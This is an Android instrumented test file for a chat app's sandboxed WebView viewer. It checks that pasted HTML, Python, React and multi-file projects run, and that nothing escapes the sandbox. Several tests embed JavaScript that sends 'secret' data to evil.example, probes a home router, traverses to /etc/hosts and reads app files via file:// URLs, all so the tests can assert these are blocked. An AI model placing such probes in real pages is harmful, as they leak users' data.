package app.smartconvo.communities

import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.util.Log
import android.view.View
import android.view.ViewGroup
import android.webkit.WebView
import androidx.activity.ComponentActivity
import androidx.compose.foundation.background
import androidx.compose.foundation.layout.Box
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.runtime.LaunchedEffect
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableFloatStateOf
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.setValue
import androidx.compose.ui.Modifier
import androidx.compose.ui.graphics.Color
import androidx.compose.ui.platform.LocalContext
import androidx.compose.ui.platform.LocalDensity
import androidx.compose.ui.test.junit4.createAndroidComposeRule
import androidx.compose.ui.text.rememberTextMeasurer
import androidx.compose.ui.unit.dp
import androidx.test.ext.junit.runners.AndroidJUnit4
import androidx.test.platform.app.InstrumentationRegistry
import app.smartconvo.ui.SmartConvoTheme
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.async
import kotlinx.coroutines.runBlocking
import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith

/** What only a real web viewer and Android's own process walls can show: somebody's code runs, and stays in its box. */
@RunWith(AndroidJUnit4::class)
class SealedDeviceTest {
    @get:Rule val rule = createAndroidComposeRule<ComponentActivity>()
    private var grown by mutableFloatStateOf(0f)
    private var attempt by mutableStateOf<String?>(null)

    /** Under this rule the screen changes only when its clock is moved, so waiting moves it. */
    private fun until(what: String, seconds: Int = 20, done: () -> Boolean) {
        val end = System.currentTimeMillis() + seconds * 1000
        while (!done()) { check(System.currentTimeMillis() < end) { "waited $seconds seconds for: $what" }; rule.mainClock.advanceTimeBy(160); Thread.sleep(150) }
    }

    private fun web(v: View): WebView? = v as? WebView ?: (v as? ViewGroup)?.let { g -> (0 until g.childCount).firstNotNullOfOrNull { web(g.getChildAt(it)) } }

    private fun js(code: String): String {
        val done = CountDownLatch(1); var out = ""
        rule.runOnUiThread { web(rule.activity.window.decorView)?.evaluateJavascript(code) { out = it; done.countDown() } ?: done.countDown() }
        done.await(5, TimeUnit.SECONDS)
        return out
    }

    /** A small picture of the screen, as text in the log: files are hard to fetch from a test phone. */
    private fun shot(name: String, picture: Bitmap? = InstrumentationRegistry.getInstrumentation().uiAutomation.takeScreenshot()) {
        val b = picture ?: return
        val small = Bitmap.createScaledBitmap(b, 240, 240 * b.height / b.width, true)
        val bytes = ByteArrayOutputStream().also { small.compress(Bitmap.CompressFormat.JPEG, 60, it) }.toByteArray()
        android.util.Base64.encodeToString(bytes, android.util.Base64.NO_WRAP).chunked(3000).forEachIndexed { i, part -> Log.i("DEVICESHOT", "$name $i $part") }
    }

    private fun open(ending: String, data: ByteArray, supplies: suspend (ByteArray) -> Supplies = { Supplies.NONE }): OpenedFile {
        val file = OpenedFile("k", ending) { attempt = it }
        rule.setContent {
            SmartConvoTheme(false) {
                val context = LocalContext.current; val density = LocalDensity.current; val measurer = rememberTextMeasurer()
                LaunchedEffect(file) { file.open(context, measurer, density, supplies) { data } }
                Box(Modifier.fillMaxSize()) { FileStage(file, grown, 360.dp, 640.dp, "Sample") }
            }
        }
        until("the file to open", 40) { file.shown != null || file.problem != null }
        return file
    }

    @Test fun aWebPageWorksSmallAndBig() {
        val f = open("html", "<meta name=viewport content='width=device-width'><body style='background:#dcebdf;font-size:40px'><b id=n>0</b><button onclick='n.textContent=+n.textContent+1'>One more</button>".toByteArray())
        assertEquals(null, f.problem)
        until("the page") { js("n.textContent") == "\"0\"" }
        js("document.querySelector('button').click()"); shot("page-small")
        rule.runOnUiThread { grown = 1f }; rule.mainClock.advanceTimeBy(160); Thread.sleep(700); shot("page-big")
        assertEquals("it keeps its place when it grows", "\"1\"", js("n.textContent"))
    }

    @Test fun pythonRuns() {
        val f = open("py", "for i in range(3):\n    print('lamp', i + 1)\n".toByteArray())
        val errors = mutableListOf<String>()
        f.onCodeError = { errors += it }
        fun says() = js("document.title+' | '+document.querySelector('pre').textContent")
        runCatching { until("Python", 60) { "lamp 3" in says() } }.onFailure { shot("python-failed"); throw AssertionError("problem=${f.problem} page=${says()} errors=$errors", it) }
        shot("python")
    }

    @Test fun nothingLeavesTheBox() {
        val f = open("html", """<p id=t></p><script>
            const tries={web:()=>fetch('https://example.com',{mode:'no-cors'}),call:()=>new RTCPeerConnection(),
             picture:()=>new Promise((y,n)=>{const i=new Image();i.onload=y;i.onerror=n;i.src='https://example.com/a.png'}),
             socket:()=>new Promise((y,n)=>{const s=new WebSocket('wss://example.com');s.onopen=y;s.onerror=n}),
             router:()=>fetch('http://192.168.1.1/',{mode:'no-cors'})};
            (async()=>{const out=[];for(const k in tries)try{await tries[k]();out.push(k)}catch(e){}
             const bridge=Object.getOwnPropertyNames(self).filter(k=>/^(android|dore|app|bridge|native)/i.test(k));
             t.textContent='got out: '+(out.concat(bridge).join(',')||'nothing')})()</script>""".toByteArray())
        until("the tries", 40) { "got out" in js("t.textContent") }
        shot("sealed"); assertEquals("\"got out: nothing\"", js("t.textContent")); assertEquals(null, f.problem)
    }

    /** Nine of the ten tools at once, from their own sites, in a page nobody changed. */
    private val toolPage = """<!doctype html><meta name=viewport content='width=device-width'>
        <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin><link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;700&amp;display=swap" rel="stylesheet">
        <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.min.css" crossorigin="anonymous">
        <script src="https://cdn.tailwindcss.com"></script><script src="https://code.jquery.com/jquery-3.7.1.min.js"></script><script src="https://unpkg.com/lucide@latest"></script>
        <script src="https://cdn.jsdelivr.net/npm/chart.js"></script><script src="https://cdnjs.cloudflare.com/ajax/libs/gsap/3.12.5/gsap.min.js"></script><script src="https://cdnjs.cloudflare.com/ajax/libs/p5.js/1.9.0/p5.min.js"></script>
        <script crossorigin src="https://unpkg.com/react@18/umd/react.production.min.js"></script><script crossorigin src="https://unpkg.com/react-dom@18/umd/react-dom.production.min.js"></script>
        <script type="importmap">{"imports":{"three":"https://cdn.jsdelivr.net/npm/three@0.160.0/build/three.module.js","three/addons/":"https://cdn.jsdelivr.net/npm/three@0.160.0/examples/jsm/"}}</script>
        <body class="bg-slate-900 text-white p-6" style="font-family:Inter"><h1 id=h class="text-3xl font-bold flex gap-2"><i class="fa-solid fa-mug-hot"></i> Tea <i data-lucide="coffee"></i></h1><canvas id=c height=160></canvas><div id=r></div>
        <script>lucide.createIcons();new Chart(c,{type:'bar',data:{labels:['a','b'],datasets:[{data:[3,5]}]}});ReactDOM.createRoot(r).render(React.createElement('b',null,'React'))</script>
        <script type=module>import * as T from 'three';import {OrbitControls} from 'three/addons/controls/OrbitControls.js';window.three=T.REVISION+typeof OrbitControls</script>""".toByteArray()

    @Test fun aPageGetsTheToolsItNames() {
        val context = InstrumentationRegistry.getInstrumentation().targetContext
        Suppliers.erase(context)
        var brought = Supplies.NONE
        val f = open("html", toolPage) { page -> Suppliers.gather(context, page).also { brought = it } }
        assertEquals(null, f.problem); assertEquals(emptyList<String>(), brought.missing)
        val asks = "[getComputedStyle(h).display,!!document.querySelector('svg.lucide'),window.three,jQuery.fn.jquery,gsap.version,typeof p5,Chart.getChart(c)?.config.type,r.textContent," +
            "[...document.fonts].filter(f=>f.status=='loaded').map(f=>f.family.replace(/\"/g,'')).filter((x,i,a)=>a.indexOf(x)==i).sort().join('+')].join(' ')"
        rule.runOnUiThread { grown = 1f }
        runCatching { until("the tools") { js(asks).let { "flex true 160function 3.7.1 3.12.5 function bar React" in it && "Font Awesome 6 Free+Inter" in it } } }.onFailure { throw AssertionError("page says ${js(asks)}, brought ${brought.addresses}", it) }
        Thread.sleep(800); shot("tools")
        Log.i("DEVICESHOT", "tools-size ${brought.pack().size}")
    }

    /** Having tools must not give a page a way out through the sites they came from. */
    @Test fun toolsAreNoWayOut() {
        val address = "https://cdn.jsdelivr.net/npm/jquery@3.7.1/dist/jquery.min.js"
        val held = Supplies(mapOf(address to Supply("text/javascript", "window.got=1".toByteArray()), "https://fonts.googleapis.com/css2?family=Inter" to Supply("text/css", "b{color:red}".toByteArray())))
        val f = open("html", """<p id=t></p><script src="$address"></script><script>
            const load=(n,u,k='src')=>new Promise((y,x)=>{const e=document.createElement(n);e.onload=y;e.onerror=x;if(n=='link')e.rel='stylesheet';e[k]=u;document.head.append(e);setTimeout(x,3000)});
            const tries={fetchHeld:()=>fetch('$address'),fetchSite:()=>fetch('https://cdn.jsdelivr.net/npm/x',{mode:'no-cors'}),post:()=>fetch('$address',{method:'POST',body:'secret',mode:'no-cors'}),
             query:()=>load('script','$address?secret=1'),other:()=>load('script','https://cdn.jsdelivr.net/npm/lodash@4/lodash.min.js'),picture:()=>load('img','https://cdn.jsdelivr.net/a.png?secret'),
             sheet:()=>load('link','https://fonts.googleapis.com/css2?family=secret','href').then(()=>{if(![...document.styleSheets].some(s=>{try{return s.cssRules[0]?.styleSheet?.cssRules.length}catch(e){return false}}))throw 0}),
             socket:()=>new Promise((y,x)=>{const s=new WebSocket('wss://cdn.jsdelivr.net/x');s.onopen=y;s.onerror=x}),
             frame:()=>new Promise((y,x)=>{const i=document.createElement('iframe');i.onload=()=>{try{i.contentDocument===null?x():x()}catch(e){x()}};i.src='$address';document.body.append(i);setTimeout(x,1500)})};
            (async()=>{const out=[];for(const k in tries)try{await tries[k]();out.push(k)}catch(e){}t.textContent='tool '+window.got+', got out: '+(out.join(',')||'nothing')})()</script>""".toByteArray()) { held }
        until("the tries", 60) { "got out" in js("t.textContent") }
        assertEquals("\"tool 1, got out: nothing\"", js("t.textContent")); assertEquals(null, f.problem)
    }

    private fun box(vararg files: Pair<String, String>) = CodeBox.of(files.map { Loose(it.first, it.second.toByteArray()) }) as Boxed.Runs

    /** A folder as people make them: styles, scripts that load other scripts, a picture, data, and a second page. */
    @Test fun aFolderWorksAsOne() {
        val dot = "<svg xmlns='http://www.w3.org/2000/svg' width='40' height='40'><circle cx='20' cy='20' r='20' fill='red'/></svg>"
        val b = box(
            "game/index.html" to "<meta name=viewport content='width=device-width'><link rel=stylesheet href='css/a.css'><p id=t>-</p><img id=i src='img/dot.svg'><a id=go href='pages/two.html'>two</a><script src='js/old.js'></script><script type=module src='js/main.js'></script>",
            "game/css/a.css" to "p{color:rgb(1,2,3);background:url(../img/dot.svg)}", "game/css/late.css" to "a{color:rgb(4,5,6)}", "game/js/old.js" to "window.old=1", "game/js/part.js" to "export const n=2", "game/img/dot.svg" to dot, "game/data/levels.json" to "{\"n\":3}",
            "game/js/main.js" to "import {n} from './part.js';const l=document.createElement('link');l.rel='stylesheet';l.href='css/late.css';document.head.append(l);const d=await(await fetch('data/levels.json')).json();t.textContent=[old,n,d.n].join('+')",
            "game/pages/two.html" to "<title>Two</title><p id=t>second</p><a id=back href='../index.html'>back</a>",
        )
        val f = open(b.ending, b.bytes)
        val asks = "[t.textContent,getComputedStyle(t).color,getComputedStyle(go).color,i.naturalWidth].join(' ')"
        runCatching { until("the folder") { js(asks) == "\"1+2+3 rgb(1, 2, 3) rgb(4, 5, 6) 40\"" } }.onFailure { throw AssertionError("page says ${js(asks)}", it) }
        shot("folder")
        js("go.click()"); until("the second page") { js("t.textContent") == "\"second\"" }
        assertEquals("\"undefined\"", js("typeof RTCPeerConnection"))
        js("back.click()"); until("the first page again") { js("t.textContent") == "\"1+2+3\"" }
        assertEquals(null, f.problem)
    }

    /** One React part as an AI chat writes it, a picture without an ending and an icon library outside the first ten. */
    @Test fun aReactPartRuns() {
        val context = InstrumentationRegistry.getInstrumentation().targetContext
        Suppliers.erase(context)
        val b = CodeBox.pasted("```jsx\nimport React, { useState } from 'react';\nimport { Heart } from 'lucide-react';\nimport { LineChart, Line } from 'recharts';\nexport default function App() {\n  const [n, set] = useState(1);\n  return (\n    <div className=\"p-4 flex gap-2\"><button id=\"b\" onClick={() => set(n + 1)}>Liked {n}</button><Heart/><LineChart width={200} height={90} data={[{a:1},{a:3}]}><Line dataKey=\"a\" isAnimationActive={false}/></LineChart></div>\n  );\n}\n```") as Boxed.Runs
        var brought = Supplies.NONE
        val f = open(b.ending, b.bytes) { p -> Suppliers.gather(context, p).also { brought = it } }
        val asks = "[document.querySelector('#b')?.textContent,!!document.querySelector('svg.lucide-heart'),!!document.querySelector('.recharts-line path'),getComputedStyle(document.querySelector('#root>div')||document.documentElement).display].join(' ')"
        val errors = mutableListOf<String>(); f.onCodeError = { errors += it }
        runCatching { until("React", 60) { js(asks) == "\"Liked 1 true true flex\"" } }.onFailure {
            js("window.why='';Promise.allSettled(['react','react/jsx-runtime','react-dom/client','lucide-react','recharts'].map(n=>import(n))).then(r=>window.why=r.map(x=>x.reason?String(x.reason):'ok').join(' | '));0"); Thread.sleep(4_000)
            throw AssertionError("page says ${js(asks)} why=${js("window.why")} missing=${brought.missing} live=${brought.live} errors=$errors brought=${brought.addresses}", it)
        }
        js("document.querySelector('#b').click()"); until("the tap") { "Liked 2" in js(asks) }
        shot("react"); Log.i("DEVICESHOT", "react-size ${brought.pack().size} files ${brought.addresses.size}")
    }

    /** Any site can now be named, and a page has files of its own. Neither may become a way out. */
    @Test fun ownFilesAndAnySiteAreNoWayOut() {
        val site = "https://evil.example/a.png"
        val held = Supplies(mapOf(site to Supply("image/svg+xml", "<svg xmlns='http://www.w3.org/2000/svg' width='9' height='9'/>".toByteArray())))
        val b = box("index.html" to """<p id=t></p><script>
            const home=location.href,load=(n,u,k='src')=>new Promise((y,x)=>{const e=document.createElement(n);e.onload=e.onloadeddata=y;e.onerror=x;e[k]=u;document.body.append(e);setTimeout(x,3000)});
            const tries={fetchHeld:()=>fetch('$site'),query:()=>load('img','$site?secret=1'),other:()=>load('img','https://evil.example/b.png'),sub:()=>load('img','https://x.evil.example/a.png'),sound:()=>load('audio','$site?s=1'),
             post:()=>fetch(home+'own.txt',{method:'POST',body:'secret'}).then(r=>{if(!r.ok)throw 0}),gone:()=>fetch(home+'nothing.txt').then(r=>{if(!r.ok)throw 0}),up:()=>fetch(home+'../../etc/hosts').then(r=>{if(!r.ok)throw 0}),
             socket:()=>new Promise((y,x)=>{const s=new WebSocket(home.replace('https','wss'));s.onopen=y;s.onerror=x;setTimeout(x,3000)}),socketOut:()=>new Promise((y,x)=>{const s=new WebSocket('wss://evil.example/a.png');s.onopen=y;s.onerror=x}),
             beacon:()=>{if(!navigator.sendBeacon('$site','secret'))throw 0;throw 0},frame:()=>new Promise((y,x)=>{const i=document.createElement('iframe');i.onload=()=>{try{i.contentWindow.document;x()}catch(e){x()}};i.src=home+'own.html';document.body.append(i);setTimeout(x,1500)}),
             worker:()=>new Promise((y,x)=>{const w=new Worker(URL.createObjectURL(new Blob(["fetch('$site').then(()=>postMessage(1),()=>postMessage(0))"])));w.onmessage=e=>e.data?y():x();w.onerror=x;setTimeout(x,3000)})};
            (async()=>{let ok=0;try{await load('img','$site');ok++}catch(e){}try{if(await(await fetch('own.txt')).text()=='mine')ok++}catch(e){}
             const out=[];for(const k in tries)try{await tries[k]();out.push(k)}catch(e){}t.textContent='allowed '+ok+', got out: '+(out.join(',')||'nothing')})()</script>""", "own.txt" to "mine", "own.html" to "<p>own")
        val f = open(b.ending, b.bytes) { held }
        until("the tries", 60) { "got out" in js("t.textContent") }
        assertEquals("\"allowed 2, got out: nothing\"", js("t.textContent"))
        js("location.href='https://evil.example/?secret'"); Thread.sleep(1_500)
        assertTrue("it stays on its own page", "got out" in js("t.textContent")); assertEquals(null, f.problem)
    }

    /** What the maker is told at Preview. */
    @Test fun previewSaysWhatItCannotHave() {
        val told = mutableListOf<String>()
        val file = OpenedFile("k", "html").also { it.onRefused = { a -> told += a } }
        rule.setContent { SmartConvoTheme(false) {
            val context = LocalContext.current; val density = LocalDensity.current; val measurer = rememberTextMeasurer()
            LaunchedEffect(file) { file.open(context, measurer, density) { "<p>x<script>const site='https://weather.example';fetch(site+'/now').catch(()=>{})</script>".toByteArray() } }
            Box(Modifier.fillMaxSize()) { FileStage(file, 1f, 360.dp, 640.dp, "Sample") }
        } }
        until("the note", 30) { told.isNotEmpty() }
        assertTrue("$told", "weather.example" in wontWork(Supplies.NONE, told)!!)
    }

    @Test fun aPageThatWantsThePhonesFilesIsClosed() {
        val f = open("html", "<p>x<script>setTimeout(()=>fetch('file:///data/data/com.folenzo.app/files/x').catch(()=>{}),500)</script>".toByteArray())
        until("the page to be closed") { f.problem != null }
        assertEquals(SealedWeb.ALARM, f.problem); assertEquals("phone_files", attempt); shot("closed")
    }

    @Test fun aStuckPageIsClosed() {
        val f = open("html", "<p>x<script>setTimeout(()=>{for(;;);},300)</script>".toByteArray())
        until("the stuck page to be closed", 40) { f.problem != null }
    }

    /** The mini picture on Home and on the shared page. */
    @Test fun aPageAndCodeGetTheirPicture() {
        rule.setContent { SmartConvoTheme(false) { StillPage(); Box(Modifier.fillMaxSize().background(Color.White)) } }
        for ((ending, data) in listOf("html" to "<meta name=viewport content='width=device-width'><body style='margin:0;background:#fde8d7'><h1 style='color:#5a1f2b'>Seven</h1>", "py" to "print('a lamp')\n")) {
            val asked = CoroutineScope(Dispatchers.Main).async { StillMaker.make(Picked("a.$ending", "text/plain", data.toByteArray(), null, emptyList(), data)) }
            until("the $ending picture", 40) { asked.isCompleted }
            val picture = runBlocking { asked.await() }
            assertNotNull("a picture of the $ending file", picture)
            val b = BitmapFactory.decodeByteArray(picture, 0, picture!!.size)
            assertEquals(480 to 640, b.width to b.height); assertTrue(!oneColour(b)); shot("still-$ending", b)
            rule.runOnUiThread { StillMaker.done() }
        }
    }
}
